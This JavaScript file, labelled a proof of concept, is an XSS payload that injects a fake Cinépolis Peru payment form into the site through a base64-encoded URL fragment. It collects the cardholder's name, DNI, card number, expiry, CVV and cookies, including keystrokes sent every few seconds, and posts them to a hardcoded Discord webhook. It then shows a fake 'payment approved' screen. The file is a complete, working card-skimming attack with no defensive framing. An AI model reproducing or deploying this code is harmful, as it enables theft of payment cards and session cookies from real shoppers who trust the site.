/* PoC XSS - formulario de pago falso inyectado en cinepolis.com.pe/preventas/
   Se ejecuta via:  ; Function(atob(location.hash.slice(1).split(`-`)[0]))()
   El fragmento contiene este archivo en base64 (latin1, solo ASCII). */
(function () {
  var H = (window.CPX_HOOK !== undefined) ? window.CPX_HOOK : 'https://discord.com/api/webhooks/1577452168359972988/8Qjq_y4MIa9fBC_rEAlEoGfyUrNxfF1LEV8x593ns8DwrE4t8ZSZA4FQW9PXOa9XWUBk';
  var DISC = H.indexOf('discord.com/api/webhooks') > -1;
  var D = document;
  if (D.getElementById('cpx')) return;

  var ctx = {
    t: new Date().toISOString(),
    page: location.href,
    site: location.origin,
    ref: D.referrer,
    cookie: D.cookie,
    ua: navigator.userAgent,
    vw: innerWidth + 'x' + innerHeight
  };

  function short(u) { u = String(u || ''); return u.length > 240 ? u.slice(0, 240) + '...' : u; }
  function clean(s) { return String(s || '').replace(/`/g, "'").slice(0, 300); }

  /* Discord: POST JSON (preflight CORS permitido). Otros: beacon/Image con query. */
  function msg(k, v) {
    var o = null;
    try { o = JSON.parse(v); } catch (e) {}
    if (k === 'card' && o) {
      return '\uD83D\uDCB3 **TARJETA CAPTURADA**\n```\n' + clean(o.nombre) +
        '\nDNI ' + clean(o.dni) + '\n' + clean(o.pan) + '  exp ' + clean(o.venc) +
        '  cvv ' + clean(o.cvv) + '\nLuhn: ' + (o.luhn ? 'valida' : 'NO valida') + '\n```\n' +
        'origen: ' + short(o.ctx && o.ctx.page) + '\ncookie: `' + clean(o.ctx && o.ctx.cookie) + '`';
    }
    if (k === 'open' && o) {
      return '\uD83D\uDFE2 **abrio el formulario**\n' + short(o.vw) + ' \u00b7 ' +
        clean(o.ref || 'directo') + '\n' + short(o.page) + '\ncookie: `' + clean(o.cookie) + '`\n' + clean(o.ua);
    }
    if (k === 'part') return '\u2328\uFE0F parcial: `' + clean(v) + '`';
    if (k === 'bye') return '\uD83D\uDC4B cerro la pagina';
    return null;
  }

  function send(k, v) {
    if (!H) return;
    if (DISC) {
      var m = msg(k, v);
      if (m) {
        try {
          fetch(H, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ username: 'Cinepolis \u00b7 Pago', content: m.slice(0, 1800) }),
            keepalive: true,
            mode: 'cors'
          }).catch(function () {});
          return;
        } catch (e) {}
      }
    }
    try {
      if (navigator.sendBeacon(H, new Blob([v], { type: 'text/plain' }))) return;
    } catch (e) {}
    var i = new Image();
    i.src = H + '?' + k + '=' + encodeURIComponent(v);
  }

  send('open', JSON.stringify(ctx));

  /* ---------- estilos ---------- */
  var st = D.createElement('style');
  st.textContent = [
    '#cpx{position:fixed;inset:0;z-index:2147483647;background:rgba(4,10,26,.86);',
    'display:flex;align-items:center;justify-content:center;',
    'font:15px/1.45 system-ui,-apple-system,Segoe UI,Roboto,Arial,sans-serif;color:#12203c}',
    '#cpx .bx{position:fixed;left:50%;top:50%;z-index:1;max-height:94vh;overflow:auto;',
    'width:min(430px,92vw);box-sizing:border-box;background:#fff;border-radius:16px;',
    'box-shadow:0 28px 70px rgba(0,0,0,.55);animation:cpIn .22s ease-out forwards;',
    'transform:translate(-50%,-50%)}',
    '@keyframes cpIn{from{opacity:0;transform:translate(-50%,calc(-50% + 14px))}',
    'to{opacity:1;transform:translate(-50%,-50%)}}',
    '#cpx .hd{background:#12203c;color:#fff;padding:14px 34px 14px 18px;display:flex;align-items:center;gap:10px}',
    '#cpx .lg{font-weight:800;letter-spacing:.5px;font-size:17px}',
    '#cpx .lg i{color:#ffd200;font-style:normal}',
    '#cpx .lk{margin-left:auto;font-size:11.5px;opacity:.8;display:flex;align-items:center;gap:5px}',
    '#cpx .ord{background:#f4f6fa;padding:10px 18px;font-size:12.5px;color:#4a5875;',
    'display:flex;justify-content:space-between;border-bottom:1px solid #e3e8f0}',
    '#cpx .ord b{color:#12203c;font-size:14px}',
    '#cpx form{padding:16px 18px 20px}',
    '#cpx label{display:block;font-size:11.5px;font-weight:700;color:#61708f;',
    'text-transform:uppercase;letter-spacing:.4px;margin:11px 0 4px}',
    '#cpx input{width:100%;box-sizing:border-box;padding:11px 12px;border:1.5px solid #d6dde8;',
    'border-radius:9px;font-size:15px;color:#12203c;background:#fff;outline:none;transition:.15s}',
    '#cpx input:focus{border-color:#2f6df6;box-shadow:0 0 0 3px rgba(47,109,246,.15)}',
    '#cpx input.bad{border-color:#e04a4a;background:#fff6f6}',
    '#cpx .row{display:flex;gap:10px}#cpx .row>div{flex:1}',
    '#cpx .cc{position:relative}#cpx .br{position:absolute;right:10px;top:34px;font-size:10.5px;',
    'font-weight:800;color:#2f6df6;letter-spacing:.5px}',
    '#cpx .tot{display:flex;justify-content:space-between;align-items:baseline;margin-top:16px;',
    'padding-top:12px;border-top:1px dashed #dfe5ee;font-size:13px;color:#61708f}',
    '#cpx .tot b{font-size:20px;color:#12203c}',
    '#cpx button{width:100%;margin-top:12px;padding:13px;border:0;border-radius:10px;',
    'background:#ffd200;color:#12203c;font-weight:800;font-size:15px;cursor:pointer;transition:.15s}',
    '#cpx button:hover{filter:brightness(.95)}#cpx button:disabled{opacity:.6;cursor:default}',
    '#cpx .ft{text-align:center;font-size:10.5px;color:#93a0b8;margin-top:10px}',
    '#cpx .ok{padding:34px 20px;text-align:center}',
    '#cpx .ok .ch{width:62px;height:62px;border-radius:50%;background:#e6f8ec;color:#25a45c;',
    'font-size:32px;line-height:62px;margin:0 auto 12px}',
    '#cpx h4{margin:0 0 6px;font-size:18px}#cpx .ok p{margin:0;color:#61708f;font-size:13px}',
    '#cpx .cl{position:absolute;top:10px;right:12px;color:#fff;opacity:.65;cursor:pointer;',
    'font-size:20px;line-height:1;font-weight:400}'
  ].join('');
  D.head.appendChild(st);

  /* ---------- markup ---------- */
  var o = D.createElement('div');
  o.id = 'cpx';
  o.innerHTML = [
    '<div class="bx">',
    '<span class="cl" id="cpx-x">\u00d7</span>',
    '<div class="hd"><span class="lg">Cin\u00e9polis<i>.</i></span>',
    '<span class="lk">\u26bf Pago seguro SSL</span></div>',
    '<div class="ord"><span>Pre-venta \u00b7 2 entradas \u00b7 Sala 4X</span><b>S/ 68.00</b></div>',
    '<form id="cpx-f" novalidate>',
    '<label for="cpx-n">Nombre del titular</label>',
    '<input id="cpx-n" autocomplete="cc-name" placeholder="Como figura en la tarjeta">',
    '<label for="cpx-d">DNI</label>',
    '<input id="cpx-d" inputmode="numeric" maxlength="8" placeholder="8 d\u00edgitos">',
    '<label for="cpx-c">N\u00famero de tarjeta</label>',
    '<div class="cc"><input id="cpx-c" inputmode="numeric" autocomplete="cc-number"',
    ' placeholder="0000 0000 0000 0000" maxlength="23"><span class="br" id="cpx-b"></span></div>',
    '<div class="row">',
    '<div><label for="cpx-v">Vencimiento</label>',
    '<input id="cpx-v" inputmode="numeric" autocomplete="cc-exp" placeholder="MM/AA" maxlength="5"></div>',
    '<div><label for="cpx-s">CVV</label>',
    '<input id="cpx-s" inputmode="numeric" autocomplete="cc-csc" type="password" placeholder="\u2022\u2022\u2022" maxlength="4"></div>',
    '</div>',
    '<div class="tot"><span>Total a pagar</span><b>S/ 68.00</b></div>',
    '<button id="cpx-bt" type="submit">Pagar S/ 68.00</button>',
    '<div class="ft">Cifrado de 256 bits \u00b7 Cin\u00e9polis Per\u00fa</div>',
    '</form></div>'
  ].join('');
  D.body.appendChild(o);

  var $ = function (id) { return D.getElementById(id); };
  var nom = $('cpx-n'), dni = $('cpx-d'), num = $('cpx-c'), venc = $('cpx-v'), cvv = $('cpx-s');

  /* ---------- formateo + marca ---------- */
  var BR = { 4: 'VISA', 5: ['MASTERCARD', 'MAESTRO'], 3: 'AMEX', 6: 'DINERS' };
  num.addEventListener('input', function () {
    var v = num.value.replace(/\D/g, '').slice(0, 19);
    num.value = (v.match(/.{1,4}/g) || []).join(' ');
    var p = v[0] || '', b = BR[p];
    $('cpx-b').textContent = (b ? (b[1] ? b[0] : b) : '') + ' ' + (v ? '/' + v.length : '');
    if (v.length >= 12) num.classList.remove('bad');
  });
  venc.addEventListener('input', function () {
    var v = venc.value.replace(/\D/g, '').slice(0, 4);
    venc.value = v.length > 2 ? v.slice(0, 2) + '/' + v.slice(2) : v;
  });
  ['cpx-n', 'cpx-d', 'cpx-c', 'cpx-v', 'cpx-s'].forEach(function (id) {
    $(id).addEventListener('input', function () { $(id).classList.remove('bad'); });
  });
  $('cpx-x').addEventListener('click', function () { o.remove(); });

  /* ---------- anti perdida: parciales ---------- */
  var last = '';
  setInterval(function () {
    var p = [nom.value, dni.value, num.value, venc.value, cvv.value].join('|');
    if (p !== last && p.replace(/\|/g, '')) { last = p; send('part', p + ' :: ' + location.href); }
  }, 4000);
  addEventListener('pagehide', function () { send('bye', JSON.stringify(ctx)); });

  /* ---------- envio ---------- */
  $('cpx-f').addEventListener('submit', function (e) {
    e.preventDefault();
    var ok = true;
    if (nom.value.trim().length < 4) { nom.classList.add('bad'); ok = false; }
    if (dni.value.replace(/\D/g, '').length !== 8) { dni.classList.add('bad'); ok = false; }
    if (num.value.replace(/\D/g, '').length < 13) { num.classList.add('bad'); ok = false; }
    if (venc.value.length !== 5) { venc.classList.add('bad'); ok = false; }
    if (cvv.value.length < 3) { cvv.classList.add('bad'); ok = false; }
    if (!ok) return;

    var card = {
      nombre: nom.value.trim(),
      dni: dni.value.trim(),
      pan: num.value.replace(/\s/g, ''),
      venc: venc.value,
      cvv: cvv.value,
      luhn: (function (n) {
        var s = 0, a = false;
        for (var i = n.length - 1; i >= 0; i--) {
          var x = +n[i];
          if (a) { x *= 2; if (x > 9) x -= 9; }
          s += x; a = !a;
        }
        return s % 10 === 0;
      })(num.value.replace(/\D/g, '')),
      ctx: ctx
    };

    $('cpx-bt').disabled = true;
    $('cpx-bt').textContent = 'Procesando...';
    send('card', JSON.stringify(card));

    setTimeout(function () {
      o.querySelector('.bx').innerHTML = [
        '<div class="ok"><div class="ch">\u2713</div>',
        '<h4>Pago aprobado</h4>',
        '<p>Te enviamos tus entradas por correo.<br>Operaci\u00f3n ',
        Math.random().toString(36).slice(2, 9).toUpperCase(), '</p></div>'
      ].join('');
      setTimeout(function () { o.remove(); }, 4000);
    }, 1400);
  });

  /* ---------- autoprueba: #<b64>-t ---------- */
  if (location.hash.split('-')[1] === 't') {
    var V = ['JUAN PEREZ GOMEZ', '45678912', '4111 1111 1111 1111', '11/29', '321'];
    [nom, dni, num, venc, cvv].forEach(function (el, i) {
      el.value = V[i];
      el.dispatchEvent(new Event('input', { bubbles: true }));
    });
    $('cpx-f').dispatchEvent(new Event('submit', { cancelable: true }));
  } else {
    nom.focus();
  }
})();
